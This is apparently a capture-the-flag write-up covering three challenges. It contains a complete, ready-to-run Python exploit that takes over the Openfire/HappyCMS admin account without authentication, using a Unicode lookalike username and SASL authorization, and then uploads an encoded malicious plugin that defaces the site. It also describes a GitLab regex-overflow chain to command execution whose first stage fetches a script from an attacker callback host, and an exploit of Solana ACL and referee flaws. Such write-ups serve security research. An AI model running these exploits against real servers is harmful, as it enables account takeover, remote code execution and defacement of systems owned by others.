**Verification note:** The original `POST /plugin-admin.jsp` that installed the plugin and its response were not captured. The `http_install` and `multipart` functions below show how the request fields and JAR were constructed; they are not a captured exchange.

**Independent request to the public homepage:**

```http
GET / HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```http
HTTP/1.1 200 OK
Date: Sat, 28 Nov 2026 05:31:50 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
Last-Modified: Sat, 28 Nov 2026 05:22:16 GMT
Content-Type: text/html
Accept-Ranges: bytes
Connection: close

<!doctype html><html><body>Hacked by Laboris</body></html>
```

The HTTP 200 response shows that the public page changed; it does not replace the missing plugin-upload capture.

**Complete Python PoC:**

```py
#!/usr/bin/env python3
"""Unauthenticated HappyCMS/Openfire 5.1.2 lab exploit.

Runs from a fresh snapshot with no target credentials or SSH access. It
registers a Unicode username, authorizes an XMPP session as admin, changes
the admin password through in-band registration, and uploads a small Openfire
plugin that replaces the public port-9090 homepage with the required marker.
"""

import argparse
import base64
import io
import json
import os
import re
import secrets
import socket
import ssl
import sys
import tempfile
import time
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
from http.cookiejar import CookieJar
from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile


MARKER = "Hacked by Laboris"
LOOKALIKE = "adm\u0131n"  # U+0131 dotless i; distinct under nodeprep.
CLASS_B85 = "%Ko~(0000%09FbB0ssRC00ayG1po#C01#?nc404UVQyzHPhx6iV{`!k20UqQX>>jT00Sr~Rtf+J00{>G3Jd@X01N>D3~FI^VJ~TKFGgu>WdQ&NbZ<~$bZ7wp7APr9YGHO^FK%gXFJ@_MWiL=+bZ9#W01g2F8ZIs`VPtJ-ZZCIbVqtJ_FKKRMWq2-VbZu-401yBX2LKWb022Td0RR$eVRm6JZfS2XW@&6?FHm80XaN8Ra%FRGY<6V<04OL-YGHO^FKl6MXD?H9a%pa7J1I<RVRm6JZfS2XW@&6?FHm80Xgdo45C9eo02crZ0RRbZZ*py6Y-xIB2ml!Y06RP(WN%}1d2nSQXmo9CK0Ii2ZEQX~VsB)5K1g9>Yh`30VtF7;VPbD`X>&X;VsB)5K0GgIbZu-t3JCxk02~JZ9Si^-03QJWA!=cEVJ~iJZ!cqLVRCb2bT3nMVQyq$a%4kjVRCb2baMd!1yxi=UpN5(8cb?oc404WX>TuMXkl`5Wppn?Xkl`5Wpq0S03iVY7;0g5VJ~iJZ!czPY-KM`aAj^!aCB*JZVCV+03-(hB@6&204D(e6KY|0VJ~iJZ!czPY-KM-X>4V40RRhka%psBQ*?4^Zf5}icPLD1VRm6JZfS2XW@&6?FHm80Xgf@5VRm6JY+-I^FGFZya#Lk-b!Bd2Wjjo2VRm6JZfS2XV`yP=b7gcdLug@gb7gcpTTE(Uc404WX>TuPX>4ULPjF>!PjGZ;Z*Ds&Olo0vVJ~iJZ!czPY-KM{VRUFa2LLGn0269qc404RZ!bwtMR;RnaCB*JZU+D>0RSIrVRm6JY+-I^FG*}{WoKb*Q*>c;Wkq;nWpH$9Z*B?zEdVYD051#xFaR+D01#?nc404UVQyzHQ*?4^Zf5}i2X<j>b!AUx0RSc_Olo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?H9a%pa7I}!i@05c2#GypXL02ggxYh^=kZew9|S7~%;LvL<#bYX6Ea{&M*C`@W$c404UVQyzHQ*?4^Zf83wOlo0vVJ~c9Zf7r3baH8KXFCc2DgZYO00jUz0RSo}Olo0vVJ~c9Zf7r3baH8KXFE)4VRm6JY+-I^FH~r9Z+Bs0Y-KwsRtEq&0RR<jVPbD`X>%`3VPbD`X>(9)b!TaA2LL<)04i^CXD@1Lc4c#KW^{L9a%C@XaAj_0X>w&RV{dMBVQFq<axYM9b!TaA0RRL;Z)9Zw01r%QZe>n&ZDM6|RAFLlWdQ&XX>MtBX<=+>dSy^-b!TaA0RTiOOmA{$FKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpX=AYGHO^FKKTtMrmwiJ1JHH01Z=gVPk7eVQ^GoVr*px07C%)F>i8bFKTIaWpi(4ba!ELWiM}VWo~9^a%C@LZ*Fv9X>Mh5FHmfCXK8LtVQyh(WpV)k4P<3=baHQbP;7N)X>I`k3R7=&a${viX>4Ty01`}LVsCP3b5Lw`XK8LOYGHO^0RRv}Z*O#SbaG*EO=WawZ)9@_07(G=B13O=Y-AvAZ*(AaaAaY0WguZ>ZE0>GXm4$0aA9X<Iv@cL1^`P6089W)2LMhC05kwk0RSXwVRm6JY+-I^FKKReZ);^QQ*?4^Zf8SpZew9|Mqy)gZ*qA70GKFDYGHO^FKl6MXD?}Pc5iECFHL21Xm4alVQyq>WpgA<Z*OaLa63$DVRm6JY+-I^FH>}KX>MmbOlo0vVJ~c9Zf7rPZgy{LWiL%-bZBp6RC#b^J4|X}c404UVQyzHQ*?4^Zf84NOlo0vVJ~c9Zf7q~Vrpe$bUP_bYGHO^FKl6MXD?}Pc5iECFGFE$Y*T4;Wjg@?3`uToWpYDoVRLh3a|ZxY0RSaxVRm6JY+-I^FKKReZ);^QO=WawZ)8YeZe(m_b0kb}Z)<gM2LMz703K>#c404UVQyzHX>N9JYh^D@Wprq7WJqCdWNc+~0RRR}Z*OaLZ~!p?IRF9x0RTGy000930RRO61^@v7Jpcdz9RL9U0RR911uC}y0kHr80096#000060096101E&C06zdg0096!0001!00aO90000uEVcj#5)HWk4*~$W02KiMPAw7`vH%(by#OG%03uhX02n$1y8tR#Ew}(Ix&Sf&02u_g05-p|0096I03QG%04M+g06qW!03rYg0000E00saL01E&R01*HZ03QGs03rYt03-kw05<>_06_o%02u%R{{SKY1P1^)2LM6`00;*F5C8!O04Njy0RTh*1^@v7Jpcdz82|tP0RR910kHr80096#000060096102}}V07U=*00IC;07n1-00;m907?J>07w8(0000A0096|08;=}02u"
PLUGIN_XML = """<?xml version="1.0" encoding="UTF-8"?>
<plugin>
  <class>laboris.LaborisPlugin</class>
  <name>Laboris Homepage</name>
  <description>HappyCMS lab verification payload</description>
  <author>Laboris</author>
  <licenseType>apache</licenseType>
  <version>1.0.0</version>
  <date>2026-11-28</date>
  <minServerVersion>5.1.0</minServerVersion>
</plugin>
"""
STREAM = (
    '<stream:stream to="{domain}" xmlns="jabber:client" '
    'xmlns:stream="http://etherx.jabber.org/streams" version="1.0">'
)


class ExploitError(Exception):
    pass


class Xmpp:
    def __init__(self, host, port):
        self.sock = socket.create_connection((host, port), timeout=10)
        self.sock.settimeout(10)
        self.buf = b""

    def send(self, xml):
        self.sock.sendall(xml.encode("utf-8"))

    def until(self, marker):
        while marker not in self.buf:
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed unexpectedly")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP response too large")
        end = self.buf.index(marker) + len(marker)
        result, self.buf = self.buf[:end], self.buf[end:]
        return result

    def iq(self, stanza_id):
        pattern = re.compile(rb"<iq\b[^>]*\bid=[\"']" + stanza_id.encode() + rb"[\"'][^>]*>")
        while True:
            found = pattern.search(self.buf)
            if found:
                start = found.start()
                if self.buf[found.end() - 2:found.end()] == b"/>":
                    end = found.end()
                else:
                    closing = self.buf.find(b"</iq>", found.end())
                    end = closing + len(b"</iq>") if closing >= 0 else -1
                if end >= 0:
                    xml, self.buf = self.buf[start:end], self.buf[end:]
                    return ET.fromstring(xml)
            data = self.sock.recv(65536)
            if not data:
                raise ExploitError("XMPP connection closed while awaiting IQ")
            self.buf += data
            if len(self.buf) > 2_000_000:
                raise ExploitError("XMPP IQ response too large")

    def stream(self, domain):
        self.send(STREAM.format(domain=domain))
        header = self.until(b"</stream:features>").decode("utf-8", "replace")
        match = re.search(r'<stream:stream[^>]+\bfrom="([^"]+)"', header)
        return match.group(1) if match else domain

    def tls(self, domain):
        self.send('<starttls xmlns="urn:ietf:params:xml:ns:xmpp-tls"/>')
        response = self.until(b"/>")
        if b"<proceed " not in response:
            raise ExploitError("XMPP server refused STARTTLS")
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        self.sock = context.wrap_socket(self.sock, server_hostname=domain)
        self.sock.settimeout(10)
        self.buf = b""
        self.stream(domain)

    def close(self):
        try:
            self.send("</stream:stream>")
        except OSError:
            pass
        self.sock.close()


def error_condition(iq):
    for element in iq.iter():
        if element.tag.endswith("}error"):
            for child in element:
                if not child.tag.endswith("}text"):
                    return child.tag.rsplit("}", 1)[-1]
    return "unknown"


def require_result(iq, action):
    if iq.attrib.get("type") != "result":
        raise ExploitError(f"{action}: IQ {iq.attrib.get('type')} ({error_condition(iq)})")


def state_path(host):
    safe = re.sub(r"[^A-Za-z0-9_.-]", "_", host)
    return Path(tempfile.gettempdir()) / f"happycms-laboris-{os.getuid()}-{safe}.json"


def save_state(path, host, password):
    fd, temporary = tempfile.mkstemp(prefix=".happycms-laboris-", dir=path.parent)
    try:
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w", encoding="utf-8") as output:
            json.dump({"host": host, "password": password}, output)
        os.replace(temporary, path)
    finally:
        if os.path.exists(temporary):
            os.unlink(temporary)


def load_state(path, host):
    try:
        value = json.loads(path.read_text(encoding="utf-8"))
    except (FileNotFoundError, ValueError):
        return None
    return value.get("password") if value.get("host") == host else None


def xmpp_register(host, port, domain, path):
    password = secrets.token_urlsafe(24)
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        con.send(
            '<iq type="set" id="reg1"><query xmlns="jabber:iq:register">'
            f"<username>{LOOKALIKE}</username><password>{password}</password>"
            "</query></iq>"
        )
        reply = con.iq("reg1")
        if reply.attrib.get("type") == "result":
            save_state(path, host, password)
            print("[1/5] Registered distinct Unicode account")
            return password, server_domain
        if error_condition(reply) == "conflict":
            known = load_state(path, host)
            if known:
                print("[1/5] Reusing account created by an earlier run")
                return known, server_domain
            raise ExploitError(
                "Unicode account already exists and its password is unknown; "
                "restore a clean target snapshot"
            )
        require_result(reply, "XMPP registration")
    finally:
        con.close()


def xmpp_take_admin(host, port, domain, password):
    con = Xmpp(host, port)
    try:
        server_domain = con.stream(domain)
        con.tls(server_domain)
        plain = base64.b64encode(f"admin\0{LOOKALIKE}\0{password}".encode()).decode()
        con.send(
            '<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" '
            f'mechanism="PLAIN">{plain}</auth>'
        )
        response = con.until(b">")
        while b"<success" not in response and b"<failure" not in response:
            response += con.until(b">")
        if b"<failure" in response:
            raise ExploitError("SASL admin authorization failed")
        con.buf = b""
        con.stream(server_domain)
        con.send(
            '<iq type="set" id="bind1">'
            '<bind xmlns="urn:ietf:params:xml:ns:xmpp-bind">'
            '<resource>laboris</resource></bind></iq>'
        )
        reply = con.iq("bind1")
        require_result(reply, "XMPP resource binding")
        jid = reply.findtext(".//{urn:ietf:params:xml:ns:xmpp-bind}jid")
        if not jid or jid.split("@", 1)[0] != "admin":
            raise ExploitError(f"SASL bound unexpected identity: {jid!r}")
        print(f"[2/5] Bound XMPP session as {jid}")

        new_password = secrets.token_urlsafe(24)
        con.send(
            '<iq type="set" id="pwd1"><query xmlns="jabber:iq:register">'
            f"<username>admin</username><password>{new_password}</password>"
            "</query></iq>"
        )
        require_result(con.iq("pwd1"), "admin password update")
        print("[3/5] Updated admin password using the impersonated XMPP session")
        return new_password
    finally:
        con.close()


def http_get(opener, url):
    with opener.open(url, timeout=12) as response:
        return response.geturl(), response.read(4_000_000)


def http_post(opener, url, data, content_type):
    request = urllib.request.Request(
        url, data=data, headers={"Content-Type": content_type}, method="POST"
    )
    with opener.open(request, timeout=20) as response:
        return response.geturl(), response.read(4_000_000)


def cookie_value(jar, name):
    for cookie in jar:
        if cookie.name == name:
            return cookie.value
    raise ExploitError(f"server did not issue {name} cookie")


def plugin_archive():
    class_bytes = base64.b85decode(CLASS_B85)
    output = io.BytesIO()
    with ZipFile(output, "w", ZIP_DEFLATED) as jar:
        jar.writestr("plugin.xml", PLUGIN_XML)
        jar.writestr("classes/laboris/LaborisPlugin.class", class_bytes)
    return output.getvalue()


def multipart(csrf, jar_bytes):
    boundary = "----Laboris" + secrets.token_hex(12)
    body = io.BytesIO()
    for name, value in (("uploadplugin", "true"), ("csrf", csrf)):
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(value.encode() + b"\r\n")
    body.write(f"--{boundary}\r\n".encode())
    body.write(
        b'Content-Disposition: form-data; name="uploadfile"; filename="laboris.jar"\r\n'
        b"Content-Type: application/java-archive\r\n\r\n"
    )
    body.write(jar_bytes + b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    return body.getvalue(), f"multipart/form-data; boundary={boundary}"


def http_install(host, http_port, password):
    base = f"http://{host}:{http_port}/"
    cookies = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))
    http_get(opener, base + "login.jsp")
    login = urllib.parse.urlencode(
        {"username": "admin", "password": password, "login": "true", "csrf": cookie_value(cookies, "csrf")}
    ).encode()
    http_post(opener, base + "login.jsp", login, "application/x-www-form-urlencoded")
    url, _ = http_get(opener, base + "plugin-admin.jsp")
    if urllib.parse.urlparse(url).path != "/plugin-admin.jsp":
        raise ExploitError(f"admin HTTP login failed; ended at {url}")
    print("[4/5] Authenticated to the admin HTTP console")
    body, content_type = multipart(cookie_value(cookies, "csrf"), plugin_archive())
    url, _ = http_post(opener, base + "plugin-admin.jsp", body, content_type)
    if "uploadsuccess=true" not in url:
        raise ExploitError(f"plugin upload was rejected; ended at {url}")
    return base


def verify_homepage(base):
    deadline = time.monotonic() + 45
    while time.monotonic() < deadline:
        try:
            with urllib.request.urlopen(base + "?check=" + secrets.token_hex(4), timeout=8) as response:
                body = response.read(1_000_000).decode("utf-8", "replace")
                if response.status == 200 and MARKER in body:
                    print(f"[5/5] Verified public homepage: {base} -> {MARKER}")
                    return
        except OSError:
            pass
        time.sleep(1)
    raise ExploitError("plugin was accepted, but public homepage did not change within 45 seconds")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", help="target IP, for example 192.168.247.128")
    parser.add_argument("--xmpp-port", type=int, default=5222)
    parser.add_argument("--http-port", type=int, default=9090)
    parser.add_argument("--domain", help="XMPP domain; defaults to target IP")
    args = parser.parse_args()
    domain = args.domain or args.host
    base = f"http://{args.host}:{args.http_port}/"
    with urllib.request.urlopen(base, timeout=10) as response:
        old = response.read(1_000_000).decode("utf-8", "replace")
        if MARKER in old:
            print(f"Homepage already contains {MARKER}: {base}")
            return
        print(f"Baseline: HTTP {response.status}, marker absent")
    password, server_domain = xmpp_register(
        args.host, args.xmpp_port, domain, state_path(args.host)
    )
    new_admin_password = xmpp_take_admin(
        args.host, args.xmpp_port, server_domain, password
    )
    verify_homepage(http_install(args.host, args.http_port, new_admin_password))
    state_path(args.host).unlink(missing_ok=True)


if __name__ == "__main__":
    try:
        main()
    except (ExploitError, OSError, ssl.SSLError, ET.ParseError) as error:
        print(f"error: {error}", file=sys.stderr)
        sys.exit(1)
```

## gitlab-org

### Approach

The challenge provides a low-privilege `player` account with write access to `player/notes`. I initially followed the regex compilation path from a public Org file. Looking further through project configuration revealed another route into Ruby's regex engine: environment authorization for the GitLab Kubernetes Agent, or KAS.

The chain has two controlled inputs. An agent configuration supplies the malicious environment pattern, while CI's `environment.name` supplies the string to match. When a push creates a pipeline, GitLab expands that environment name and filters agent authorizations on the server. The filter reaches an integer overflow in Onigmo; after adapting the payload to the supplied Ruby build, the GitLab process executes a command.

The tested target was GitLab EE 16.11.10 with Ruby 3.1.4 on amd64. The chain requires the supplied `player` credentials and write access to that account's project; it needs neither administrator privileges nor a CI runner. Its regex bytecode, register slots, and gadget offsets are specific to this build.

### Root cause

#### From project configuration to the environment matcher

The agent configuration lives at `.gitlab/agents/qwb-lab/config.yaml`. Its `ci_access.projects[].environments` entry controls the allowed environment patterns. The CI job's `environment.name` supplies the environment being checked. These excerpts show where the two inputs go; the scripts generate the actual payloads:

```yaml
# .gitlab/agents/qwb-lab/config.yaml
ci_access:
  projects:
    - id: player/notes
      environments:
        - "<pattern generated by the script>"
```

```yaml
# .gitlab-ci.yml
stages: [deploy]
variables:
  PAYLOAD: "<environment name generated by the script>"
bridge_probe:
  stage: deploy
  environment:
    name: $PAYLOAD
  trigger:
    project: player/notes
    branch: qwb-nonexistent
```

The bridge job does not need to run. A push invokes `PostReceive` and begins creating a pipeline. During the seed stage, GitLab computes variables, expands the environment name, and builds Kubernetes-related variables; filtering agent authorizations is part of that process. It happens before later environment-record validation, so the job does not need a runner and the final validity of the environment name is not the relevant gate.

The filter eventually calls `Gitlab::Ci::EnvironmentMatcher`. In the challenge's GitLab 16.11.10 build, the key methods are:

```ruby
def wildcard_match?(environment)
  return false unless wildcard?

  wildcard_regex.match?(environment)
end

def wildcard?
  pattern.include?('*')
end

def wildcard_regex
  @wildcard_regex ||= Regexp.new(pattern.gsub('*', '.*'))
end
```

The intention is to support `*` as a wildcard, but the result is compiled with `Regexp.new` without escaping the other regex metacharacters. I placed the only `*` inside the regex comment `(?#𐐀*)`. Substitution changes it to `(?#𐐀.*)`, satisfying the wildcard check without changing the payload that follows. After KAS synchronized, a GraphQL query confirmed that the malicious pattern had reached the agent authorization configuration.

#### Turning a short pattern into an oversized compiled program

The underlying bug is in Ruby's bundled Onigmo engine. In upstream Ruby 3.1.4, `regcomp.c` uses this multiplication when deciding whether to expand a quantifier. The upstream source explains the mechanism; it has not been established as a byte-for-byte copy of the target package's source:

```c
(tlen + SIZE_OP_PUSH) * qn->upper <= QUANTIFIER_EXPAND_LIMIT_SIZE
```

The lengths involved are signed integers. A carefully constructed repeated body makes the multiplication cross the signed 32-bit limit, producing a bad size check and causing the compiler to emit a huge amount of regex bytecode. In the saved research notes, `{60791}` repeats a roughly 35,327-byte body 60,791 times; including the remaining code gives approximately 2,147,563,809 bytes. The input pattern itself is only 404 UTF-8 bytes, or 405 after wildcard substitution, and the matched environment name is 102 bytes. These compiled-size figures come from notes on an isolated Ruby experiment; the raw compiler output was not retained.

The oversized bytecode also wraps an alternation jump into a character-class bitmap under our control. The resulting Onigmo bytecode writes a pointer to a command in the environment name into saved `r12`, then replaces the saved return address with a shell-execution gadget in the target's `libruby`. The relevant register and return-address slots were checked in an isolated target Ruby process. They are specific to this amd64 build.

The character-class bitmap construction was adapted from Rapid7's [CVE-2026-97229 PoC](https://github.com/jburgess-r7/CVE-2026-97229-PoC) for the challenge's Ruby 3.1.4 layout. The original PoC uses a different entry point from this KAS environment-matching route. [Ruby's advisory](https://www.ruby-lang.org/en/news/2026/10/23/regexp-fixes-for-gitlab-cves/) describes the related Onigmo compiled-size bug; I have not assigned another entry point's CVE to this KAS path.

### Exploitation and verification

The full run writes the agent and CI configurations, starts a temporary `agentk`, waits for KAS to synchronize the pattern, and pushes an empty commit to trigger automatic pipeline creation. The first stage fetches a shell script from the attacking machine. That script runs `gitlab-rails runner` in the GitLab process context and creates a system broadcast containing `Hacked by Laboris`.

The saved notes for November 28, 2026 record `exit=0` and `broadcast_id=1` from the full run. A separate anonymous request to `/` then redirected to `/users/sign_in`, which returned HTTP 200 and contained the marker. The change came from system broadcast data, not an edit to the login template. A separate isolated Ruby experiment recorded `uid=998(git)`, but the full network run did not separately record its process UID; the raw Git HTTP exchange and complete terminal output were not retained either.

[Download the gitlab-org scripts](gitlab-org-poc.zip). The archive contains the trigger and its Onigmo payload builder. The private lab addresses have been replaced with documentation addresses, and the password is supplied through an environment variable. The run needs Python, `requests`, Git, Docker, the matching `agentk` image, and a callback address reachable by the target. The first-stage command must fit within 28 bytes:

```bash
python3 -m pip install requests
read -r -s -p 'player password: ' QWB_PLAYER_PASSWORD; printf '\n'
export QWB_PLAYER_PASSWORD
python3 gitlab_org_exp.py \
  --url http://192.0.2.10 \
  --callback-host 192.0.2.20 --callback-port 8000
```

Replace the example IPs with the target and callback addresses. The script attempts to restore the CI and agent configurations, revoke its temporary token, and remove its containers. The broadcast remains until it expires or the snapshot is restored. Compiling the regex requires about 2 GiB of memory and may crash a worker.

## magic

### Approach

`magic` is an on-chain rock-paper-scissors arena built on Solana. We upload an agent and play 100 rounds against the house bot. The challenge's demonstration instructions require **more than 90 wins**: at least 91 out of 100.

An agent that always plays the same move will not get there. The referee's flow offered two bugs to combine. First, an ACL update for the bot's private choice account did not check whether the existing member had signed, so I could add my own wallet and read the bot's move. Second, after invoking the agent, the referee selected the return data from the latest successful transaction for the agent's address without binding it to the transaction the referee had just submitted. Once the bot's move was visible, a second agent transaction could supply the winning response.

The full local run finished with **100 wins, 0 losses, and 0 ties**. The two bugs are useful together: reading the bot's move does not by itself control the referee's choice, and overriding a return value alone does not reveal which move will win.

### Root cause

#### Match entry and private accounts

Port 1337 presents a 24-bit SHA-256 proof of work, then accepts a Base64-encoded Solana SBF agent on one line and offers `PLAY` and `STATUS`. Each round, the referee first submits the house bot's `make_choice` instruction and then invokes our agent. A normal agent must return exactly one byte: `0`, `1`, or `2`.

The bot's move lives in a `PlayerChoice` PDA. The first eight bytes are its discriminator; offset `48` is an `Option` tag and offset `49` holds the move when the tag is `1`. A normal test wallet cannot read this private account directly through QFS. The bot's public key and the game ID are public, but its private key is not available to us.

#### ACL updates check a public key but not its signature

The ACL program's permission-update instruction has discriminator `7`. When the protected account itself has not signed, the program scans the existing mutable members for the supplied authority's public key. The problem is that it accepts a matching key without checking whether that authority signed.

A transaction signed by our own wallet can therefore pass the bot's public key as a **read-only, non-signing** authority and replace the mutable member with our wallet. Here is the exploit’s instruction construction, simplified to show a single new member:

```python
payload = struct.pack("<Q", 7) + b"\x01" + b"\x03" + bytes(payer.pubkey())
metas = [
    AccountMeta(payer.pubkey(), True, True),   # our wallet signs and pays
    AccountMeta(bot, False, False),            # bot public key, no signature
    AccountMeta(choice, False, False),
    AccountMeta(permission, False, True),
    AccountMeta(VAULT_ID, False, True),
    AccountMeta(MAGIC_ID, False, False),
]
```

The instruction data consists of little-endian `u64` value `7`, private flag `01`, member flag `03`, and our 32-byte public key. QFS permits the ACL-program instruction through. With our wallet listed, an authenticated QFS query can read `PlayerChoice`. This still requires our own wallet and a valid token; it is not an anonymous read.

A separate ACL check returned `value: null` before the update and a complete 58-byte account afterward, then restored the original ACL. That check used an account from an inactive match whose choice tag was `None`. It proved unauthorized account access, not disclosure of a move in progress. The subsequent 100-round run exercised the live read as part of the combined chain.

#### Which agent transaction does the referee read?

After submitting its agent invocation, the referee waits for confirmation and sleeps for about 350 ms. It then queries recent successful transactions by the agent's program address and reads a transaction's `returnData`. It checks the return-data program ID and byte format, but does not compare the transaction signature with the one it submitted. A second successful transaction to the same agent during that window can therefore be selected instead.

Our agent returns `0` for the referee's normal round data. If a separate call starts with `MAGC`, it returns the next byte as the move. The core of the Rust agent used in the run is:

```rust
let choice = if data.len() >= 5 && &data[..4] == b"MAGC" && data[4] < 3 {
    data[4]
} else {
    0
};
set_return_data(&[choice]);
```

For each round, the script changes the ACL, sends `PLAY`, and polls until it sees both the bot's move and a new transaction at the agent address. It computes `(bot_move + 1) % 3` and sends `MAGC || winning_move || nonce`; the nonce makes the extra transactions distinct. Settlement restores the bot's permission member, so the ACL update is repeated for the next round.

### Exploitation and verification

The order of operations is the important part of the match runner:

```python
access = ensure_access(rpc, token, payer, bot, choice, permission)
baseline = latest_signatures(rpc, agent, None)
watermark = baseline[0] if baseline else None
io.sendline(b"PLAY")

# Wait for the bot's choice and a new transaction at the agent address.
while time.monotonic() - start < 2.0:
    value = read_choice(rpc, token, choice)
    if value.get("disc_ok") and value.get("option") == 1 and value.get("move") in (0, 1, 2):
        bot_move = value["move"]
    signatures = latest_signatures(rpc, agent, watermark)
    if signatures:
        judge_signature = signatures[0]
    if bot_move is not None and judge_signature is not None:
        break
    time.sleep(0.005)

winning = (bot_move + 1) % 3
injection = send_move(rpc, token, payer, agent, winning, round_num)
```

The excerpt omits timer initialization and timeout handling; both are present in the full script. The saved log contains only transaction-signature prefixes, and the referee's full transaction-fetch RPC record was not retained. The combined-run evidence therefore consists of those logs together with the reconstructed referee logic. A separate single-round script for the referee flaw was syntax-checked but not run.

The end of the full run on November 29, 2026 was:

```text
round 98: bot=1 reply=2 ... ok: round 98 — you scissors vs bot paper — win (98W/0L/0T)
round 99: bot=0 reply=1 ... ok: round 99 — you paper vs bot rock — win (99W/0L/0T)
round 100: bot=1 reply=2 ... ok: round 100 — you scissors vs bot paper — win (100W/0L/0T)
scoreboard after 100: 100W/0L/0T cleared=True
```

The ellipses stand in for each line's signature prefixes and elapsed time. `/state` also recorded `round=100`, `finished=true`, and `cleared=true`. The page displays a threshold of 90, while the challenge's demonstration instructions say “more than 90”; 100 wins satisfies both.

![Magic Arena local verification showing 100 wins in 100 rounds](magic-success.png)

[Download the magic scripts and agent](magic-poc.zip). The archive includes the match runner, its helper scripts, agent source, and the SBF v0 build used with this environment. Private lab addresses have been replaced with a documentation address. Prepare a 32-byte seed for your own wallet and its valid QFS JWT in local private files before running. In the experiment, I signed in with my own wallet through QFS `/auth/challenge` and `/auth/login`; the archive does not obtain a token for you:

```bash
python3 -m venv .venv
. .venv/bin/activate
python -m pip install -r requirements.txt
python solve.py --host 192.0.2.10 \
  --rpc http://192.0.2.10:6699/ --web http://192.0.2.10:8080 \
  --seed-file "$SEED_FILE" --token-file "$QFS_TOKEN_FILE" --rounds 100
```

Replace the example address with the target's address. Uploading an agent starts a new match and resets the web scoreboard. The archive contains neither the wallet seed nor the token.
